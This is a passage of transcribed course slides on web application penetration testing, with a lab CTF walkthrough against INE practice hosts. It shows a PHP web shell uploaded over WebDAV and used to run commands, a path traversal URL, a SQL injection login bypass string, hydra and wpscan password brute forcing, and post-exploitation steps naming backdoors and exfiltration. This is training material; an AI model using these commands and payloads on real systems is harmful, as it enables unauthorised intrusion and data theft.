< Content-Type: text/html
```

## PAGE 27

**[55]** curl -v -A "aniket" -X OPTIONS aniketpandey.tech

```text
curl -v -A "aniket" -X OPTIONS aniketpandey.tech
Host aniketpandey.tech:80 was resolved.
IPv6: (none)
IPv4: 216.198.79.65, 64.29.17.65
Trying 216.198.79.65:80...
Connected to aniketpandey.tech (216.198.79.65) port 80
OPTIONS / HTTP/1.1
Host: aniketpandey.tech
User-Agent: aniket
Accept: */*

Request completely sent off
HTTP 1.0, assume close after body
HTTP/1.0 308 Permanent Redirect
Content-Type: text/plain
Location: https://aniketpandey.tech/
Refresh: 0;url=https://aniketpandey.tech/
server: Vercel
Closing connection
Redirecting...
```

## PAGE 28

**[56]** curl -X POST demo.ine.local/login.php

The login page returned a different response than before. The response contains 302 redirects.

```text
curl -X POST demo.ine.local/login.php \
 -d "name=john&password=password" -v
Note: Unnecessary use of -X or --request, POST is already inferred.
Host demo.ine.local:80 was resolved.
IPv6: (none)
IPv4: 192.173.83.3
Trying 192.173.83.3:80...
Connected to demo.ine.local (192.173.83.3) port 80
POST /login.php HTTP/1.1
Host: demo.ine.local
User-Agent: curl/8.8.0
Accept: */*
Content-Length: 27
Content-Type: application/x-www-form-urlencoded

upload completely sent off: 27 bytes
HTTP/1.1 302 Found
Date: Tue, 23 Jul 2024 10:37:31 GMT
Server: Apache
X-Powered-By: PHP/5.5.9-1ubuntu4.25
Set-Cookie: PHPSESSID=n4i80lalf84kgs9afqcr10cm45; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate,
 post-check=0, pre-check=0
Pragma: no-cache
Set-Cookie: Name=John; expires=Thu, 22-Aug-2024 10:37:31 GMT;
 Max-Age=2592000; path=/
Location: /index.php
Content-Length: 0
Content-Type: text/html
Connection #0 to host demo.ine.local left intact
```

## PAGE 29

**[57]** Step 3: Uploading a file with the PUT method

Commands:

```text
echo "Hello World" > hello.txt
curl demo.ine.local/uploads/ --upload-file hello.txt
```

```text
<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>
```

**[58]** Step 11: Deleting the File

Request, as shown in the Burp Suite raw view:

```text
DELETE /uploads/hello.txt HTTP/1.1
Host: demo.ine.local
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0)
 Gecko/20100101 Firefox/115.0
Accept: text/html,application/xhtml+xml,
 application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Cookie: PHPSESSID=4alhmvp4otdqb86sggbni8kfu7; Name=John
Upgrade-Insecure-Requests: 1
Referer: http://demo.ine.local/uploads
```

## PAGE 30

**[59]** OPTIONS /uploads/ request and response

| Request | Response |
|---|---|
| OPTIONS /uploads/ HTTP/1.1 | HTTP/1.1 200 OK |
| Host: 192.191.151.3 | Date: Tue, 25 Jul 2023 23:20:18 GMT |
| User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:68.0) Gecko/20100101 Firefox/68.0 | Server: Apache |
| Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8 | DAV: 1,2 |
| Accept-Language: en-US,en;q=0.5 | DAV: http://apache.org/dav/propset/fs/1 |
| Accept-Encoding: gzip, deflate | MS-Author-Via: DAV |
| Connection: close | Allow: OPTIONS, GET, HEAD, POST, DELETE, TRACE, PROPFIND, PROPPATCH, COPY, MOVE, LOCK, UNLOCK |
| Cookie: PHPSESSID=r84g5cidtsfh469bpcuhlj9bd1 | Content-Length: 0 |
| Upgrade-Insecure-Requests: 1 | Connection: close |
|  | Content-Type: httpd/unix-directory |

**[60]** Uploading a web shell with curl

```text
root@attackdefense:~# curl http://192.191.151.3/uploads/ \
 --upload-file /usr/share/webshells/php/simple-backdoor.php
```

```text
<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>
```

The presenter first listed the webshell directory:

```text
root@attackdefense:~# ls /usr/share/webshells/php/
findsocket/  php-backdoor.php  php-reverse-shell.php
qsd-php-backdoor.php  simple-backdoor.php
```

**[61]** Index of /uploads

```text
Index of /uploads
Name                  Last modified        Size  Description
Parent Directory      -                    -
simple-backdoor.php   2023-07-25 23:23     328
```

## PAGE 31

**[62]** Executing commands through the uploaded backdoor

Request:

```text
GET /uploads/simple-backdoor.php?cmd=cat+/etc/*release| HTTP/1.1
Host: 192.191.151.3
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:68.0)
 Gecko/20100101 Firefox/68.0
Accept: text/html,application/xhtml+xml,
 application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: close
Cookie: PHPSESSID=r84g5cidtsfh469bpcuhlj9bd1
Upgrade-Insecure-Requests: 1
```

Response:

```text
HTTP/1.1 200 OK
Date: Tue, 25 Jul 2023 23:26:07 GMT
Server: Apache
X-Powered-By: PHP/5.5.9-1ubuntu4.25
Vary: Accept-Encoding
Content-Length: 425
Connection: close
Content-Type: text/html

<!-- Simple PHP backdoor by DK (http://michaeldaw.org) -->
<pre>DISTRIB_ID=Ubuntu
DISTRIB_RELEASE=14.04
DISTRIB_CODENAME=trusty
DISTRIB_DESCRIPTION="Ubuntu 14.04.5 LTS"
NAME="Ubuntu"
VERSION="14.04.5 LTS, Trusty Tahr"
ID=ubuntu
ID_LIKE=debian
PRETTY_NAME="Ubuntu 14.04.5 LTS"
VERSION_ID="14.04"
HOME_URL="http://www.ubuntu.com/"
```

## PAGE 32

**[63]** HTTPS

- Now that you have an understanding of how HTTP works, let us explore how it is secured/protected.
- By default, HTTP requests are sent in clear-text and can be easily intercepted or mangled by an attacker on the way to its destination.
- Moreover, HTTP does not provide strong authentication between the two communicating parties.
- HTTPS (Hypertext Transfer Protocol Secure) is a secure version of the HTTP protocol, which is used to transmit data between a user's web browser and a website or web application.
- HTTPS provides an added layer of security by encrypting the data transmitted over the internet, making it more secure and protecting it from unauthorized access and interception.

**[64]** HTTPS (continued)

- HTTPS is also commonly referred to as HTTP Secure.
- HTTPS is the preferred way to use and configure HTTP and involves running HTTP over SSL/TLS.
- SSL (Secure Sockets Layer) and TLS (Transport Layer Security) are cryptographic protocols used to provide secure communication over a computer network, most commonly the internet.
- They are essential for establishing a secure and encrypted connection between a user's web browser or application and a web server.

## PAGE 33

**[65]** Spidering

- Spidering is the process of automatically discovering new resources (URLs) on a web application/site.
- It typically begins with a list of target URLs called seeds, after which the Spider will visit the URLs and identified hyperlinks in the page and adds them to the list of URLs to visit and repeats the process recursively.
- Spidering can be quite loud and as a result, it is typically considered to be an active information gathering technique.
- We can utilize OWASP ZAP's Spider to automate the process of spidering a web application to map out the web application and learn more about how the site is laid out and how it works.

**[66]** Crawling

- Crawling is the process of navigating around the web application, following links, submitting forms and logging in (where possible) with the objective of mapping out and cataloging the web application and the navigational paths within it.
- Crawling is typically passive as engagement with the target is done via what is publicly accessible, we can utilize Burp Suite's passive crawler to help us map out the web application to better understand how it is setup and how it works.

**[67]** Web Application Penetration Testing CTF 1

In this lab environment, you will be provided with GUI access to a Kali Linux machine. The target website is accessible at http://target.ine.local.

Objective: Identify web application vulnerabilities in the target website and capture all the flags hidden within the environment.

Useful wordlists:

```text
/usr/share/wordlists/dirb/common.txt
/usr/share/seclists/Usernames/top-usernames-shortlist.txt
/root/Desktop/wordlists/100-common-passwords.txt
```

Flags to Capture:

- Flag 1: Sometimes, important files are hidden in plain sight. Check the root ('/') directory for a file named 'flag.txt' that might hold the key to the first flag.
- Flag 2: Explore the structure of the server's directories. Enumeration might reveal hidden treasures.
- Flag 3: The login form seems a bit weak. Trying out different combinations might just reveal the next flag.
- Flag 4: The login form behaves oddly with unexpected inputs. Think of injection techniques to access the 'admin' account and find the flag.

Tools: Nmap, Gobuster, Hydra.

Lab panel: 0 of 4 flags captured.

## PAGE 34

**[68]** gobuster dir against the target

```text
gobuster dir -w /usr/share/wordlists/dirb/common.txt \
 --url http://target.ine.local
```

```text
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
[+] Url: http://target.ine.local
[+] Method: GET
[+] Threads: 10
[+] Wordlist: /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes: 404
[+] User Agent: gobuster/3.6
[+] Timeout: 10s
Starting gobuster in directory enumeration mode
/about (Status: 200) [Size: 2858]
/login (Status: 200) [Size: 3377]
/logout (Status: 302) [Size: 189] [--> /]
/secured (Status: 308) [Size: 251] [--> http://target.ine.local/secured/]
Progress: 4614 / 4615 (99.98%)
```

**[69]** File Viewer page

The browser is at `target.ine.local/view_file?file=file1.txt`. The page is titled "File Viewer" and shows a list of application attacks: Path Traversal (Directory Traversal), Cross-Site Scripting (XSS), SQL Injection (SQLi), Cross-Site Request Forgery (CSRF), Security Misconfigurations, Command Injection, File Upload Attacks, Insecure Direct Object References (IDOR), XML External Entity (XXE) Attacks.

## PAGE 35

**[70]** Flag 2 from the secured directory

```text
target.ine.local/secured/flag.txt
FLAG2_05b4fa9d2b1e49e2bcebf4c6aaef6a92
```

**[71]** Flag 1 through path traversal

```text
target.ine.local/view_file?file=../../../../flag.txt
FLAG1_556aa9542f7d436498429d6e1fa6a230
```

**[72]** Login page

The page is titled "CTF Challenge" with a Log In form: Username, Password. Footer: "2024 CTF Challenge. ALL rights reserved."

**[73]** hydra against the login form

```text
hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
 -P /root/Desktop/wordlists/100-common-passwords.txt \
 target.ine.local http-post-form \
 "/login:username=^USER^&password=^PASS^:F=Invalid username or password"
```

```text
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak
Hydra (https://github.com/vanhauser-thc/thc-hydra)
 starting at 2026-12-04 21:57:35
[DATA] max 16 tasks per 1 server, overall 16 tasks,
 1700 login tries (1:17/p:100), ~107 tries per task
[DATA] attacking http-post-form:
 //target.ine.local:80/login:
 username=^USER^&password=^PASS^:F=Invalid username or password
[80][http-post-form] host: target.ine.local
 login: guest password: butterfly1
```

## PAGE 36

**[74]** Flag 3 on the user profile

```text
target.ine.local/profile/?name=Bob+Guest
User Profile
guest
Name: Bob Guest
Mobile: 9876543810
456 Adam St, NY
FLAG3_b19f2a2669e9462db4a0678a6c955301
```

## PAGE 37

**[75]** Flag 4 through SQL injection in the login form

Username field:

```text
admin' OR "1=1"; --
```

Result page:

```text
Admin Account
8876743810
56 Admin St, NY
FLAG4_f370893e50bc4ef0ad9d574737e4d4c7
```

**[76]** nikto against the file inclusion page

```text
nikto -h http://demo.ine.local/index.php?page=arbitrary-file-inclusion.php \
 -Tuning 5 -o nikto.html -Format htm
```

## PAGE 38

**[77]** File & Directory Bruteforcing

File and directory bruteforcing (often called content discovery or directory enumeration) is a technique used to discover hidden or unlinked files, directories, and endpoints on a web server.

Web applications often expose only a subset of their actual structure through visible links and menus. Behind the scenes, there may be:

- Admin panels (/admin, /dashboard)
- Backup files (.bak, .old, .zip)
- Development or test endpoints (/test, /dev, /staging)
- API routes not referenced in the frontend
- Configuration or debug files

**[78]** Why it is performed

File and directory bruteforcing is performed because what you can't see can still be exploitable. Its main goals are:

- Expand the attack surface: Discover functionality that wasn't intended to be public.
- Identify sensitive entry points: Admin portals, internal tools, upload directories, or APIs.
- Find misconfigurations: Exposed backups, source files, or forgotten development artifacts.
- Enable further attacks: Discovered endpoints may lead to:
  - Authentication bypass
  - File upload vulnerabilities
  - Information disclosure
  - SQL injection, XSS, or logic flaws

**[79]** Gobuster

Gobuster is a fast, command-line enumeration tool written in Go that is commonly used during the reconnaissance and enumeration phase of web application penetration tests.

It performs bruteforce-style discovery using wordlists and is designed to be efficient, simple, and scriptable.

## PAGE 39

**[80]** Gobuster modes

Gobuster supports multiple enumeration modes, the most relevant for web app pentesting being:

- Directory & file enumeration (dir mode)
  - Bruteforces directories and files on a web server
  - Supports file extensions (e.g. .php, .js, .txt)
  - Filters results based on HTTP status codes
  - Helps uncover hidden routes and functionality
- Virtual host enumeration (vhost mode)
  - Discovers hidden virtual hosts on a target domain
  - Useful when applications behave differently per hostname
- DNS subdomain enumeration (dns mode)
  - Bruteforces subdomains using DNS queries
  - Helpful for mapping the full application ecosystem

**[81]** gobuster dir against demo.ine.local

```text
gobuster dir -u http://demo.ine.local \
 -w /usr/share/wordlists/dirb/common.txt
```

```text
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
[+] Url: http://demo.ine.local
[+] Method: GET
[+] Threads: 10
[+] Wordlist: /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes: 404
[+] User Agent: gobuster/3.6
[+] Timeout: 10s
```

**[82]** Filtering status codes

```text
gobuster dir -u http://demo.ine.local \
 -w /usr/share/wordlists/dirb/common.txt -b 403,404,301
```

## PAGE 40

**[83]** Content Management Systems (CMS)

Content Management Systems (CMS) play a crucial role in web application security testing as they are commonly targeted by attackers due to their widespread use.

Understanding CMSs in the context of security testing is essential for identifying and mitigating vulnerabilities effectively.

A Content Management System (CMS) is a software application or platform that allows users to create, manage, and publish digital content on the web.

CMSs simplify the process of building and maintaining websites by providing a user-friendly interface for content creation, editing, and organization.

**[84]** Why Target CMSs?

CMSs are integral to web applications and websites, making them a prime target for security testing for several reasons:

- Ubiquity: CMSs like WordPress, Drupal, and Joomla power a significant portion of websites on the internet. Their widespread use makes them attractive targets for attackers.
- Complexity: CMSs are feature-rich, offering various plugins, themes, and customization options. This complexity can introduce security vulnerabilities.
- Regular Updates: CMSs frequently release updates and security patches to address vulnerabilities. Testing ensures that these updates are applied correctly.
- User Data: CMSs often handle sensitive user data, making security crucial to protect against data breaches.

## PAGE 41

**[85]** Common Security Concerns With CMSs

- Vulnerabilities: CMSs can have vulnerabilities like SQL Injection, Cross-Site Scripting (XSS), Cross-Site Request Forgery (CSRF), and more, which need to be identified and patched.
- Authentication and Authorization: Testing should verify that user authentication and authorization mechanisms are robust and that user roles and permissions are correctly enforced.
- Configuration Issues: Misconfigurations, default credentials, and overly permissive settings can lead to security vulnerabilities.
- Plugin and Theme Security: CMSs allow the installation of plugins and themes, which can introduce vulnerabilities if not developed and maintained securely.

**[86]** CMS Security Testing/Pentesting Methodology (part 1)

Information Gathering & Enumeration

- Identify CMS and CMS version
- Identify users, plugins and themes
- Perform directory and file enumeration

Vulnerability Scanning

- Test for common misconfigurations and vulnerabilities.
- Perform vulnerability scanning/analysis to identify potential vulnerabilities/misconfigurations in plugins and themes.

Authentication Testing

- Perform username enumeration and brute force attacks on login pages.
- Assess session handling for weaknesses and potential session fixation vulnerabilities.

## PAGE 42

**[87]** CMS Security Testing/Pentesting Methodology (part 2)

Exploitation

- Identify and exploit known vulnerabilities in the CMS core.
- Identify and exploit vulnerabilities in plugins/extensions and themes.

Post-Exploitation

- Identify ways to maintain access to CMS after exploitation in the form of a backdoor or web shell.
- Attempt to extract data from the CMS or the underlying server.

**[88]** Introduction to WordPress

WordPress is one of the most popular and widely used Content Management Systems (CMS) for building websites and web applications.

It is an open-source CMS, which means its source code is available for examination and modification by the community.

WordPress is highly modular, allowing users to extend its functionality through plugins and themes.

It provides an intuitive user interface for content management, making it accessible to non-technical users.

In the context of web application security testing, understanding WordPress is crucial, as it is a frequent target for attackers.

## PAGE 43

**[89]** Common WordPress Vulnerabilities

- Vulnerable Plugins and Themes: Plugins and themes often contain vulnerabilities that can be exploited.
- Brute Force Attacks: Attackers may attempt to guess login credentials through brute force attacks.
- SQL Injection: WordPress sites can be vulnerable to SQL injection attacks if input validation is inadequate.
- Cross-Site Scripting (XSS): XSS vulnerabilities can be introduced through plugins, themes, or custom code.
- Cross-Site Request Forgery (CSRF): CSRF attacks may compromise the security of a WordPress site if authorization mechanisms are weak.
- Insecure Configuration: Misconfigurations, weak passwords, and overly permissive settings can lead to security issues.

**[90]** WordPress Pentesting Methodology (part 1)

Information Gathering & Enumeration:

- Port scanning and service enumeration (Web Server, Database etc)
- Identify the version of WordPress running.
- Enumerate/identify the list of themes and plugins installed on the WordPress site as well as their respective versions.
- Perform file & directory enumeration to identify hidden or sensitive resources.

Vulnerability Scanning:

- Identify common WordPress misconfigurations and vulnerabilities.
- Perform automated vulnerability scanning with tools like WPScan to identify vulnerabilities in WordPress plugins and themes.

Authentication Testing:

- Perform brute-force attacks on /wp-admin.php or /wp-login.php to obtain valid credentials.
- Test WordPress for session management vulnerabilities.

## PAGE 44

**[91]** WordPress Pentesting Methodology (part 2)

Exploitation:

- Identify and exploit publicly known vulnerabilities in WordPress themes and plugins (XSS, SQLi etc).

Post-Exploitation:

- Establish persistence on WordPress site/Web Server via web shells or backdoors to maintain access.
- Exfiltrate sensitive data from the WordPress site or underlying server.

**[92]** nmap service scan against demo.ine.local

```text
root@INE:~# sudo nmap -Pn -sS -sV -T4 demo.ine.local
Starting Nmap 7.92 ( https://nmap.org ) at 2026-01-27 02:29 IST
Stats: 0:00:06 elapsed; 0 hosts completed (1 up),
 1 undergoing Service Scan
Service scan Timing: About 0.00% done
Nmap scan report for demo.ine.local (192.230.225.3)
Host is up (0.000028s latency).
Not shown: 999 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
MAC Address: 02:42:C0:E6:E1:03 (Unknown)
```

**[93]** wpscan basic scan

```text
wpscan --url http://demo.ine.local
```

**[94]** wpscan with a user and a password list

```text
root@INE:~# wpscan --url http://demo.ine.local -U admin \
 -P /root/Desktop/wordlists/100-common-passwords.txt \
 s3-spidering-wordlist.txt
```

The second line on the slide is cut off at the right edge and reads `-P /root/Desktop/wordlists/100-` then `ords.txt` on the next line. It is the same `100-common-passwords.txt` path. The trailing `s3-spidering-wordlist.txt` argument is reproduced as displayed; verify what it is meant to be.
